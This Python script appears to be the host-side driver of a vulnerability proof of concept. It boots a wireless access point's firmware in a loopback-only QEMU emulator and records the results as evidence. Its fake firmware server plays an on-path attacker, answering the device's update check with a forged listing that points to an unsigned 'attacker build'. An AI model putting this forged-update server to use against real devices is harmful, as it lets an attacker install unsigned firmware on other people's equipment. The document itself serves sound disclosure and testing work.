#!/usr/bin/env python3
"""Host-side driver of the B07-16 PoC. Start it through run_poc.sh (loopback-only network namespace).

It boots the unmodified vendor EWS377AP v3 userland (QEMU ARM virt, generic 6.1 armmp kernel, same
recipe as emulation_evidence/run_vm.py), runs an attacker-controlled "firmware server" on host
loopback, waits for the in-guest PoC script and records: QEMU command line, serial console,
guest log of the PoC (virtio-serial), every HTTP request the device sent (cloud.log) and the
HTTP answers of the web UI.
"""
import argparse
import datetime
import gzip
import hashlib
import http.server
import json
import os
import re
import shlex
import shutil
import signal
import socket
import subprocess
import threading
import time
from pathlib import Path

POC_IDS = {'7330': 'genuine', '7331': 'forged', '7332': 'corrupted'}


def now():
    return datetime.datetime.now().astimezone().isoformat(timespec='seconds')


def note(*a):
    print(now(), *a, flush=True)


class Cloud(http.server.BaseHTTPRequestHandler):
    protocol_version = 'HTTP/1.1'
    images = {}
    listing = b''
    logfp = None

    def do_GET(self):
        path = self.path
        kind, body, ctype = None, b'not found', 'text/plain'
        code = 200
        if path.startswith('/ews/lastfwlist'):
            kind, body, ctype = 'lastfwlist', self.listing, 'application/json'
        else:
            m = re.match(r'^/ews/download\.php\?p=(\d+)$', path)
            if m and m.group(1) in self.images:
                kind, body, ctype = 'download:' + POC_IDS[m.group(1)], self.images[m.group(1)], 'application/octet-stream'
            else:
                code = 404
        self.send_response(code)
        self.send_header('Content-Type', ctype)
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)
        self.log_get(path, kind, code, len(body), hashlib.sha256(body).hexdigest()[:16])

    def log_get(self, path, kind, code, n, sha):
        line = '%s  %s "%s %s %s"  Host=%s  User-Agent=%s  -> %d, %d bytes, sha256=%s\n' % (
            now(), self.client_address[0], self.command, path, self.request_version,
            self.headers.get('Host'), self.headers.get('User-Agent'), code, n, sha)
        self.logfp.write(line)
        self.logfp.flush()
        note('cloud:', line.split('  ', 1)[1].rstrip())

    def handle_one_request(self):
        try:
            super().handle_one_request()
        except Exception as e:  # keep serving; the error goes to the driver log
            note('cloud handler error:', repr(e))

    def do_PUT(self):
        """The guest uploads its transcript (/progress/... periodically, /upload/... once at the end)."""
        n = int(self.headers.get('Content-Length') or 0)
        body = self.rfile.read(n)
        name = 'poc.log' if self.path.startswith('/upload/') else 'poc.progress.log' if self.path.startswith('/progress/') else None
        code = 200 if name else 404
        self.send_response(code)
        self.send_header('Content-Length', '2')
        self.end_headers()
        self.wfile.write(b'ok')
        if name:
            (Path(args.out) / name).write_bytes(body)
        note('cloud: PUT %s -> %s, %d bytes, complete=%s' % (
            self.path, name, len(body), b'=== B07-16 POC DONE ===' in body))

    def log_message(self, *a):
        pass


def open_cloud_log(out):
    """Access log of the fake server (text mode: handlers write str)."""
    return (Path(out) / 'cloud.log').open('a', encoding='utf-8')


def free_port():
    s = socket.socket()
    s.bind(('127.0.0.1', 0))
    p = s.getsockname()[1]
    s.close()
    return p


def curl(out, tag, url, extra=()):
    cmd = ['/usr/bin/curl', '-q', '--noproxy', '*', '--http1.1', '-sS', '-i', '--raw', '--connect-timeout', '5',
           '--max-time', '20', '-H', 'Host: 192.168.0.1', '-H', 'Connection: close'] + list(extra) + [url]
    try:
        r = subprocess.run(cmd, capture_output=True, timeout=25)
        out, err = r.stdout, r.stderr
    except subprocess.TimeoutExpired:
        out, err = b'', b'curl: timeout'
    (Path(args.out) / (tag + '.http')).write_bytes(out)
    (Path(args.out) / (tag + '.stderr')).write_bytes(err)
    note(tag, 'status line:', out.split(b'\r\n')[0][:70] or err[:70], 'bytes', len(out))
    return out


def main():
    global args
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument('--lab', required=True, help='dir with entry.sh, observe.sh, guest_poc.sh, mkramfs.py')
    ap.add_argument('--work', required=True, help='dir holding rootfs/ and the original SquashFS volume')
    ap.add_argument('--rootfs', required=True)
    ap.add_argument('--image', required=True, help='original ubi_rootfs SquashFS')
    ap.add_argument('--modules', default=str(Path.home() / 'datasets/kernels/arm_virt/modules'))
    ap.add_argument('--kernel', default=str(Path.home() / 'datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp'))
    ap.add_argument('--genuine', required=True)
    ap.add_argument('--forged', required=True)
    ap.add_argument('--corrupted', required=True)
    ap.add_argument('--out', required=True, help='output directory for all logs')
    ap.add_argument('--timeout', type=int, default=1500)
    ap.add_argument('--memory', default='768')
    args = ap.parse_args()
    lab, work, out = Path(args.lab), Path(args.work), Path(args.out)
    out.mkdir(parents=True, exist_ok=True)
    work.mkdir(parents=True, exist_ok=True)
    ports = {80: free_port(), 443: free_port(), 'cloud': free_port()}

    imgs = {'genuine': Path(args.genuine).read_bytes(), 'forged': Path(args.forged).read_bytes(),
            'corrupted': Path(args.corrupted).read_bytes()}
    md5 = {k: hashlib.md5(v).hexdigest() for k, v in imgs.items()}
    sha = {k: hashlib.sha256(v).hexdigest() for k, v in imgs.items()}
    # what an on-path attacker sends instead of the vendor's /ews/lastfwlist answer
    listing = ('[{"model":"EWS377APv3","ver":"9.9.9.9","id":"7331","file_size":"%d","release_date":"2026-12-29",'
               '"change_log":"B07-16 PoC build","md5sum":"%s","sku":"FCC","comment":"attacker build",'
               '"file_name":"EWS377APv3-PoC-unsigned.bin","type":"ap"}]' % (len(imgs['forged']), md5['forged']))
    Cloud.images = {k: v for k, v in (('7330', imgs['genuine']), ('7331', imgs['forged']), ('7332', imgs['corrupted']))}
    Cloud.listing = listing.encode()
    (out / 'cloud-listing.json').write_text(listing + '\n')
    info = {'images': {'md5': md5, 'sha256': sha}, 'ports': ports, 'cloud_listing': listing}
    (out / 'inputs.json').write_text(json.dumps(info, indent=1) + '\n')
    note('serving: genuine %s forged %s corrupted %s' % (md5['genuine'], md5['forged'], md5['corrupted']))

    # guest PoC script with the firmware-server address filled in (slirp host address = 10.0.2.2)
    # guest PoC script with the firmware-server address filled in (slirp host address = 10.0.2.2);
    # staged copies of the lab scripts go into the initramfs next to the unchanged vendor tree
    staged = work / 'lab'
    staged.mkdir(exist_ok=True)
    for f in ('entry.sh', 'observe.sh'):
        shutil.copyfile(lab / f, staged / f)
    poc = (lab / 'guest_poc.sh').read_text().replace('@@CLOUD@@', '10.0.2.2:%d' % ports['cloud'])
    (staged / 'poc.sh').write_text(poc)
    r = subprocess.run(['python3', '-I', str(lab / 'mkramfs.py'), '--rootfs', args.rootfs, '--image', args.image,
                        '--lab', str(staged), '--modules', args.modules, '--out', str(work / 'boot.cpio.gz')],
                       capture_output=True, text=True)
    (out / 'mkramfs.log').write_text(r.stdout + r.stderr)
    note('mkramfs rc', r.returncode, r.stdout.strip().splitlines()[-1] if r.stdout.strip() else r.stderr[-300:])
    if r.returncode != 0:
        raise SystemExit('mkramfs failed')
    assert ('10.0.2.2:%d' % ports['cloud']).encode() in gzip.open(work / 'boot.cpio.gz', 'rb').read(), 'poc.sh not in initramfs'

    cloud_log = open_cloud_log(out)
    Cloud.logfp = cloud_log
    httpd = http.server.ThreadingHTTPServer(('127.0.0.1', ports['cloud']), Cloud)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    note('fake firmware server listening on 127.0.0.1:%d (guest reaches it as 10.0.2.2:%d)' % (ports['cloud'], ports['cloud']))

    forward = ','.join('hostfwd=tcp:127.0.0.1:%d-10.0.2.15:%d' % (v, p) for p, v in ((80, ports[80]), (443, ports[443])))
    cmd = ['qemu-system-arm', '-name', 'B07-16-poc', '-accel', 'tcg', '-M', 'virt,highmem=off', '-cpu', 'cortex-a15',
           '-m', args.memory, '-smp', '2', '-display', 'none', '-monitor', 'none', '-no-reboot',
           '-kernel', args.kernel, '-initrd', str(work / 'boot.cpio.gz'),
           '-append', 'console=ttyAMA0,115200 rdinit=/lab/entry.sh rootfstype=ramfs loglevel=7 panic=-1',
           '-serial', 'file:' + str(out / 'console.log'), '-pidfile', str(work / 'virt.pid'),
           '-netdev', 'user,id=net0,net=10.0.2.0/24,dhcpstart=10.0.2.15,' + forward,
           '-device', 'virtio-net-device,netdev=net0',
           '-device', 'virtio-serial-device,id=vser',
           '-chardev', 'file,id=diag,path=' + str(out / 'guest.log'),
           '-device', 'virtserialport,chardev=diag,name=lab.diag',
           '-chardev', 'file,id=poc,path=' + str(out / 'poc.log'),
           '-device', 'virtserialport,chardev=poc,name=lab.poc']
    (out / 'qemu.cmd').write_text(shlex.join(cmd) + '\n')
    note('qemu cmd written to', out / 'qemu.cmd')
    stop = lambda *a: (_ for _ in ()).throw(KeyboardInterrupt())
    signal.signal(signal.SIGHUP, stop)
    signal.signal(signal.SIGTERM, stop)
    with (out / 'qemu.log').open('wb') as err:
        proc = subprocess.Popen(cmd, stdin=subprocess.DEVNULL, stdout=err, stderr=err)
    start = time.monotonic()
    note('QEMU pid', proc.pid)
    try:
        done = False
        while time.monotonic() - start < args.timeout:
            time.sleep(3)
            if proc.poll() is not None:
                note('QEMU exited early with', proc.returncode)
                break
            marks = []
            for f in ('poc.log', 'poc.progress.log', 'console.log'):
                if (out / f).exists():
                    marks.append(b'=== B07-16 POC DONE ===' in (out / f).read_bytes())
            if any(marks):
                note('PoC done marker seen at t=%d s' % (time.monotonic() - start))
                done = True
                break
            if int(time.monotonic() - start) % 60 < 3:
                note('t=%d s, console bytes %d, poc.log bytes %d' % (
                    time.monotonic() - start, (out / 'console.log').stat().st_size,
                    (out / 'poc.log').stat().st_size if (out / 'poc.log').exists() else 0))
        time.sleep(3)
        if proc.poll() is None:
            curl(out, 'http-index', 'http://127.0.0.1:%d/' % ports[80])
            curl(out, 'https-luci', 'https://127.0.0.1:%d/cgi-bin/luci' % ports[443], ('-k',))
    finally:
        if proc.poll() is None:
            note('stopping own QEMU', proc.pid)
            proc.terminate()
            try:
                proc.wait(timeout=10)
            except subprocess.TimeoutExpired:
                proc.kill()
                proc.wait()
        note('QEMU exit status', proc.returncode, 'after %d s' % (time.monotonic() - start))
        (out / 'vm.exit').write_text(str(proc.returncode) + '\n')
        httpd.shutdown()
        cloud_log.close()
        (out / 'run.json').write_text(json.dumps(
            {'started': datetime.datetime.fromtimestamp(time.time() - (time.monotonic() - start)).astimezone().isoformat(timespec='seconds'),
             'seconds': round(time.monotonic() - start), 'poc_done': done, 'qemu_exit': proc.returncode}, indent=1) + '\n')


if __name__ == '__main__':
    main()
